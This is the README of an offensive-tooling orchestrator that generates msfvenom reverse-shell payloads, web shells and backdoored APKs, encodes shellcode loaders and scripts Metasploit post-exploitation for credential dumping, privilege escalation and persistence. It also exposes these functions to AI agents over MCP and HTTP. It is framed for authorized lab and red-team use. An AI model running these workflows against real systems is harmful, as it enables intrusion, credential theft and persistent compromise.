# thetustrat

![Rust](https://img.shields.io/badge/Rust-1.90%2B-orange?logo=rust&logoColor=white)
![Tests](https://img.shields.io/badge/tests-167%20passed-brightgreen)
![Clippy](https://img.shields.io/badge/clippy-0%20warnings-brightgreen)
![Stage](https://img.shields.io/badge/Stage-v0.1.0-yellow)
![Legacy](https://img.shields.io/badge/Legacy-TheFatRat%20GPL--3.0-blue)
[![License: MIT](https://img.shields.io/badge/License-MIT-green)](LICENSE)

**An offensive-tooling orchestrator that fails fast with context, or ships a verified artifact. Never a false success.**

![thetustrat — crab banner](assets/banner.svg)

`thetustrat` is a Rust rewrite of the idea behind [TheFatRat](https://github.com/Screetsec/TheFatRat) (bash, frozen in 2022): generate payloads with `msfvenom`, package them, start listeners and automate post-exploitation. It is not a 1:1 port — it is a new tool that keeps the flows that still work and drops what no longer does.

> **Authorized lab use only.** Using it against systems without prior mutual consent is illegal. The authors assume no liability for misuse. The binary **never runs** what it generates: it produces artifacts and scripts, and verifies them without executing them.

---

## Why it exists, honestly

TheFatRat died of four things, and none of them was "not enough payloads":

| Legacy problem | What `thetustrat` does |
|---|---|
| Swallowed errors (`>>$log 2>&1` and carry on) | Every external process returns verified success or a structured error with the exact command, a stderr tail and a fix hint |
| "Done!" with 0-byte files | Per-artifact post-conditions: magic bytes (`MZ`/`PE\0\0`, ELF, ZIP, Mach-O), size, SHA-256, APK signer |
| Unquoted variables, predictable temp paths | Typed specs validated at the boundary; isolated runs in a `tempdir` with atomic rename |
| Bundled, stale toolchain | `doctor` checks minimum version, pinned absolute path and permissions; nothing bundled in the repo |

**What Rust does not fix:** the real value still lives in msfvenom, apktool, Flutter and mingw. No evasion is worth anything here — MMX/chainxor do not beat a modern EDR; they are build reliability and reproducibility, nothing more. If you are after "more offensive power", this is not your project.

## Compared with TheFatRat 1.9.8

| Capability | TheFatRat (bash) | thetustrat |
|---|---|---|
| Host platform | Linux (Kali) | macOS · Linux · Windows (single binary) |
| msfvenom payloads | Interactive menu | 13 closed routes, `--dry-run`, `--json` |
| APK | smali injection (breaks on split APKs / v2-v3 signing) | Flutter carrier signed with your keystore, cert ≠ debug key |
| Windows executables | 1,100 lines of `echo >> file.c` | Real C++ templates, reproducible flags, cross mingw or MSVC via `vswhere` |
| Listeners | `.rc` + menu | Validated `.rc`, `--launch` CLI only, post-exploitation `--autorun` |
| Post-exploitation | 5 scripts referencing deleted Metasploit modules | 13 scripts with modules verified against master on 2026-12-01 |
| Encoders | Random shikata chains, no tests | `mmx` (x86) and `chainxor` v2 (one seed per 256-byte chunk: no size cap) with a versioned format, a golden vector and a Rust↔C++ differential test |
| Errors | Buried logs | Stable serializable codes, self-correcting MCP agents |
| Agent | — | MCP server (`rmcp`) on the same core (`mcp` feature) |
| Provenance | — | `runs/<id>/manifest.json`: params, versions, SHA-256, timestamp |

## Installation

Requirements: Rust 1.90+ (`rustup`). External tools are validated by `doctor`, not installed by the build. Unlike TheFatRat’s root `setup.sh`, nothing touches the system package manager.

```bash
git clone https://github.com/liusc45/thetustrat && cd thetustrat
./install.sh                     # cargo build --release → ~/.local/bin/thetustrat
# or: cargo build --release && cargo test
```

Then diagnose the environment (exit code 1 if anything is missing):

```bash
thetustrat doctor                    # presence + permissions + minimum version of every tool
thetustrat doctor --fix              # installs what tools.toml pins (SHA-256) or prints the exact command
thetustrat doctor --tool msfvenom    # a single tool
```

Optional lab boundary: copy `scope.example.toml` to `$THETUSTRAT_HOME/scope.toml` to restrict `LHOST`/`RHOSTS` to allowlisted CIDRs/domains.

`THETUSTRAT_HOME` (default `~/.local/share/thetustrat`) holds the pinned toolchain, config and outputs. Nothing touches the system or asks for root.

## Usage

Every route supports `--dry-run` (prints the exact argv without running anything) and `--json` (machine output; errors on stderr with a stable code).

### Payloads (`payload`)

```bash
thetustrat payload windows_x64_exe --lhost 10.0.0.5 --lport 4444 --out shell.exe
thetustrat payload linux_x64_elf   --lhost 10.0.0.5 --lport 4444 --encoder x86/xor_dynamic
thetustrat payload web_php         --lhost lab.example --lport 8080 --dry-run
thetustrat payload --lhost 10.0.0.5 --lport 4444 android_apk_raw --json
```

Routes: `windows_x64_exe` · `windows_x86_exe` · `linux_x64_elf` · `android_apk_raw` · `osx_macho` · `web_php` · `web_jsp` · `web_war` · `cmd_sh` · `cmd_pl` · `cmd_py`. The table (payload, arch, format, verification kind) lives in one place: `src/spec.rs`.

### Listeners (`listen`)

```bash
thetustrat listen windows_x64_exe --lhost 10.0.0.5 --lport 4444           # writes <output_dir>/listeners/<name>.rc
thetustrat listen web_php --lhost 10.0.0.5 --lport 8080 --launch           # also runs msfconsole -q -r (CLI only)
thetustrat listen windows_x64_exe --lhost 10.0.0.5 --lport 4444 --autorun recon
```

The `.rc` is rendered from already-validated values: a `\n` inside a value would be a `!cmd` in msfconsole, so CR/LF/NUL, whitespace and a leading `-`/`!` are rejected at the boundary. `run -z` (not `exploit -j`) is deliberate: in script mode `-j` would kill the handler on exit.

### Post-exploitation (`post`)

`.rc` scripts for an existing Meterpreter session. The only input that reaches msfconsole is a **numeric session id**, an already-validated listener address and a DC IP; nothing free-form.

```bash
thetustrat post recon --session 2 --dry-run
thetustrat post privesc-linux --lhost 10.0.0.5 --lport 4444 --session 2
thetustrat post privesc-windows --lhost 10.0.0.5 --lport 4444 --rhosts 10.0.0.10 --session 2
msfconsole -q -r ~/.local/share/thetustrat/output/post/recon.rc
```

Catalog (verified against `rapid7/metasploit-framework` master, 2026-12-01):

| Script | Platform | Intrusive | Requires | What it does |
|---|---|---|---|---|
| `sysinfo` | multi | no | — | `sysinfo`, `getuid`, `getpid`, `env` |
| `recon` | Windows | no | — | VM, users, apps, Chrome/IE, shares, domains, devices, USB, LNK, SNMP |
| `network` | Windows | no | — | `netstat`/`arp`/`route`, `arp_scanner`, `ping_sweep` |
| `privesc` | multi | no | — | `getsystem` + `local_exploit_suggester` |
| `privesc-linux` | Linux | **yes** | `--lhost --lport` | suggestions + `exploit/linux/local/cve_2026_46300_fragnesia` (2026 kernel LPE) |
| `privesc-windows` | Windows | **yes** | `--lhost --lport --rhosts` | suggestions + `exploit/windows/local/ntlm_relay_2_self` (relay to the DC → SYSTEM) |
| `migrate` | Windows | no | — | `post/windows/manage/priv_migrate` (no fragile `migrate -n wininit.exe`) |
| `credentials` | multi | no | — | Firefox, FileZilla, SSH, ecryptfs, `credential_collector`, autologon, WinSCP, Outlook |
| `hashdump` | multi | no | — | `smart_hashdump` (Windows) + `hashdump` (Linux) |
| `linux-recon` | Linux | no | — | VM, `enum_system`, `enum_network`, `enum_configs` |
| `persist-telemetry` | Windows | **yes** | `--lhost --lport` | `exploit/windows/persistence/telemetry` (CompatTelRunner task, SYSTEM) |
| `persist-bits` | Windows | **yes** | `--lhost --lport` | `exploit/windows/persistence/bits` |
| `persist-powershell` | Windows | **yes** | `--lhost --lport` | `exploit/windows/persistence/powershell_profile` |

Modules that carry a payload run with `run -j` so they never block the console. Modules that **no longer exist** on master are excluded on purpose (`killfw`, `credential_collector` on its old path, `env_env`, `enum_patches`), as is `pidgin_cred` (dead app).

### Compiling Windows executables (`build`)

```bash
thetustrat build --target windows-x64-gnu --shellcode sc.bin --dry-run
thetustrat build --target windows-x86-gnu --shellcode sc.bin --encoder mmx                  # x86 only (MMX stub)
thetustrat build --target windows-x64-gnu --shellcode sc.bin --encoder chainxor             # any target, portable C++
thetustrat build --target windows-x64-gnu --shellcode sc.bin --encoder chainxor --seed 0x0101010101010101 --badchars 00,0a,0d,ff
thetustrat build --target windows-x64-msvc --shellcode sc.bin                                # Windows host only
```

`chainxor` v2 searches one 32-bit seed per 256-byte chunk, so the cost no longer depends on the payload size (v1 could not go past ~2 KiB). The blob is versioned; a build fails hard if its serialized output still contains a badchar; `--dry-run` takes every decision a real build takes, only the compiler is skipped.

Reproducible flags (`-Os -s --gc-sections -static-libgcc -static-libstdc++ --no-insert-timestamp -ffile-prefix-map`) → same input, same SHA-256. PE verification without executing: `MZ` → `PE\0\0` at `0x3c`, `Machine/Magic` consistent with the target. `x64 + mmx` is a clear error, not a broken build.

### Android carrier (`apk`)

```bash
export THETUSTRAT_KEYSTORE_PASS='...'
thetustrat apk --lhost 10.0.0.5 --lport 4444 --keystore ~/.config/thetustrat/carrier.jks --ks-alias carrier
```

Generates the payload, packs it into a Flutter 3.50.1 project (Gradle 9.5.0 + AGP 9.3.1 + SDK 36 + pinned JDK 17), signs with **your** keystore and verifies: `apksigner verify` v2+v3, certificate ≠ debug key, `zipalign -P 16`, `aapt2 dump badging`, embedded payload JAR with a matching SHA-256. Passwords travel **only through environment variables**; a test fails if `pass:` ever shows up in an argv.

### Utilities

```bash
thetustrat verify shell.exe          # type by magic bytes, size, SHA-256, PE header (offset, machine, arch)
thetustrat verify lib.so              # ELF class + e_machine; Mach-O bits + cputype (same idea as the PE header)
thetustrat pump sc.bin --target 1048576 --max 268435456
thetustrat doctor --carrier           # Flutter/Java/Gradle/SDK pins of the APK carrier
thetustrat iocs                       # IOC presets this build knows about (mirai)
thetustrat iocs --preset mirai --format yara          # the YARA rule as text
thetustrat iocs --preset mirai --format credentials   # the default-credential list (62 pairs)
thetustrat audit --cidr 10.0.0.0/30 --ports 22,23,80 # lab inventory: needs scope.toml, never leaves it
thetustrat config                    # effective configuration (TOML)
```

`audit` is the lab-safe shape of a scanner: a TCP exposure scan with a concurrency cap and a rate cap, where every finding carries the banner that produced it. Each destination is checked against `scope.toml` right before the socket is opened, and without a scope the audit refuses to run. It never attempts a login and never distributes anything; the report lands under `output/audit/` as a manifest artifact. The `mirai` IOC preset is derived from public facts about that family (no code copied): see `reviews/mirai-integration-plan.md` for what was taken and what was deliberately left out.

Every published artifact is recorded in `runs/<id>/manifest.json` (parameters, tool versions, SHA-256, timestamp): chain of custody for the engagement report and a way to check idempotency without re-running.

## Architecture

```
src/
  main.rs / commands.rs / cli.rs   parsing, handlers, presentation (the only place that prints)
  spec.rs        closed routes → payload/arch/format; RFC 1123 Lhost; deny_unknown_fields
  exec.rs        the SINGLE runner: tokio::process, process_group, timeout → group kill,
                 env_clear + synthetic PATH, cwd=tempdir, stdout/stderr drained concurrently
  verify.rs      post-conditions per artifact kind
  tools.rs       tools.toml embedded (include_str!), absolute resolution, minimum version
  msfvenom.rs    spec → argv adapter; generate + verify + atomic publish
  listener.rs    anti-injection .rc rendering; AutoRunScript
  post.rs        post-exploitation catalog; fixed lines + typed parameters
  cpp.rs         C++ templates + encoders; mingw / MSVC (vswhere)
  flutter.rs     Flutter carrier, pins, sign+verify
  apk.rs         flutter | apktool facade
  doctor.rs      version checks + --fix
  manifest.rs    per-run provenance
  encoder.rs     shared encoder primitives: O(1) badchars, trait, checked decode errors, metrics
  mmx.rs         qword XOR encoder (x86 MMX decoder stub)
  chainxor.rs    v2: one seed per 256-byte chunk, versioned format, golden vector
  audit.rs       scope-guarded TCP exposure scan (concurrency + rate caps)
  iocs.rs        IOC presets, YARA rule and credential list as functions
  scope.rs       scope.toml: allowed CIDRs / domains / expiry, checked at the point of use
  secret.rs      environment secrets readable only under THETUSTRAT_KEYSTORE_*
  publish.rs     atomic publication: NamedTempFile + persist
  pump.rs        pure std pumper, atomic (7 tests)
  mcp.rs         MCP server on the same core (`mcp` feature)
  http.rs        axum: MCP Streamable HTTP + `/v1` JSON API, token/loopback gate (`http` feature)
templates/       listener.rc.j2, cpp/*, flutter_carrier/**
lab/             Kali + pinned Metasploit Dockerfile, compose; `--ignored` E2E
```

Rules that hold the design together: nothing prints below the CLI boundary (stdio purity for MCP); a single owner of process execution; no `trait Adapter` until a second real generator exists; `#![forbid(unsafe_code)]`; files ≤ 400 lines.

## Security model

- **MCP/CLI → spec boundary**: closed enums, `u16`, strict RFC 1123, rejection of `\r\n\0`, a leading `-` (argument injection) and `..`/separators in output names.
- **Spec → argv**: arrays, never `sh -c`. Contextual escaping in templates.
- **Toolchain**: canonical absolute path, ownership + `mode & 0o022 == 0`, SHA-256 downloads, `tools.toml` embedded in the binary.
- **Secrets**: keystores outside the repo, `--ks-pass env:`/0600 file, argv/stderr redaction before logs and responses.
- **MCP never executes**: no `msfconsole`, no `doctor --fix`, no `pump`; confined outputs (canonicalize + `O_NOFOLLOW`); build semaphore.
- **Declared limits**: real roundtrips (decoding and running a payload) happen only in `lab/` or a lab VM; CI never executes artifacts.

## Lab

```bash
docker compose -f lab/compose.yml run --rm lab cargo test -- --ignored --nocapture
```

Builds a Kali image with pinned Metasploit and mingw and runs the E2E tests that need a real `msfvenom`. No network (`network_mode: none`).

## MCP and HTTP API (axum)

The same core is served two ways, always under the same rules (it never executes artifacts):

```bash
thetustrat mcp                              # stdio, for opencode/Claude Desktop (`mcp` feature)
thetustrat serve --addr 127.0.0.1:8787      # axum: MCP Streamable HTTP at /mcp + JSON API at /v1 (`http` feature)
THETUSTRAT_HTTP_TOKEN=... thetustrat serve --addr 0.0.0.0:8787   # outside loopback requires a token
```

| Method | Route | Body | Returns |
|---|---|---|---|
| GET | `/health` | — | `{ ok, name, version }` |
| GET | `/v1/payloads` | — | route table (the one from `spec.rs`) |
| GET | `/v1/doctor` | — | tool report (read-only) |
| GET | `/v1/iocs` | `?preset=mirai` | IOC presets (read-only; same data as `thetustrat iocs`) |
| POST | `/v1/payload` | `{ route, lhost, lport, encoder?, out? }` | verified artifact with SHA-256 |
| POST | `/v1/listener` | `{ route, lhost, lport, name }` | written `.rc` (never launches msfconsole) |
| POST | `/v1/post` | `{ script, session?, lhost?, lport?, rhosts? }` | post-exploitation `.rc` + content |
| POST | `/v1/apk` | `{ lhost, lport, keystore, ks_alias, store_pass_env?, key_pass_env?, out? }` | signed, verified APK |
| POST | `/mcp` | JSON-RPC | MCP Streamable HTTP: `doctor`, `iocs`, `list_payloads`, `generate_payload`, `create_listener`, `backdoor_apk` |

Front-end security: unknown fields are rejected (`deny_unknown_fields`), without a token only loopback binds are allowed and any external bind without `THETUSTRAT_HTTP_TOKEN` is refused, `Host` allowlist against DNS rebinding, a 2-concurrent-build semaphore, errors with a stable `code` so an agent can self-correct. Keystore passwords **never** travel in the body: only the environment variable name.

Complementary to Metasploit's official MCP plugin (`load mcp`), which operates inside a running console.

## Roadmap

- [x] Phases 0-1: diagnosis, foundation, 62 tests
- [x] Phase 2: listener, manifest, `doctor --fix`, `verify`, pump CLI, Flutter carrier
- [x] Phase 3: `build cpp`, `mmx`, `chainxor`, post-exploitation updated to 2026
- [x] Phase 4: MCP stdio server + axum (`/mcp` Streamable HTTP, `/v1` JSON) — 167 tests with `--all-features`
- [ ] opencode skill (`skills/thetustrat/SKILL.md`)
- [ ] apktool-injection route, Sliver/Donut adapters (this is where `trait Adapter` is born if needed)
- [ ] Pending msfvenom flags: `-b` badchars, `-i` iterations, `-n` nopsled; 6.5 malleable HTTP profiles

## Credits and license

**`thetustrat` is MIT-licensed** — see [LICENSE](LICENSE). All its code is new.

Original idea and flows: **TheFatRat** by Edo Maland ~ @screetsec — see
**[AUTHORS.md](AUTHORS.md)** for the full credit list, including the multi-agent contributors.
TheFatRat itself is GPL-3.0: only the idea and the UX are credited here, no code is shared.
The multi-agent plans and reviews behind this design live in `PLAN.md` and `reviews/`.
Metasploit is a Rapid7 project; Flutter is a Google project.

## Known gaps in v0.1.0 (read before an engagement)

From the self-audit in `reviews/agy-gap-audit.md`, the honest state:

- **Two of the carriers are still inert by design.** `build` without an encoder and `apk` produce a
  *verified container*, but the loader shim that would decode/run the payload is still a `TODO`
  in the templates (`templates/cpp/carrier.cpp`, `MainActivity.kt`). Treat those artifacts as
  build-system output, not as a working carrier; the lab roundtrip is pending. A warning is
  printed on every such build. `build --encoder mmx` and `--encoder chainxor` *do* decode and run
  the payload (chainxor since v2, with an RW → RX transition instead of RWX); their end-to-end
  roundtrip is only meaningful inside the lab VM.
- The Windows host build path now **type-checks for `x86_64-pc-windows-msvc`** (and CI checks
  it), but it is still untested end-to-end on a real Windows machine.
- The HTTP `/v1/*` routes now share the `/mcp` Host allowlist (421 before auth), the build
  semaphore and a constant-time token comparison; without a token only loopback binds are allowed.
- `Via::Apktool` is being wired; the opencode skill ships in `skills/thetustrat/SKILL.md`;
  failed artifacts are retained under `output/failures/` for diagnosis.
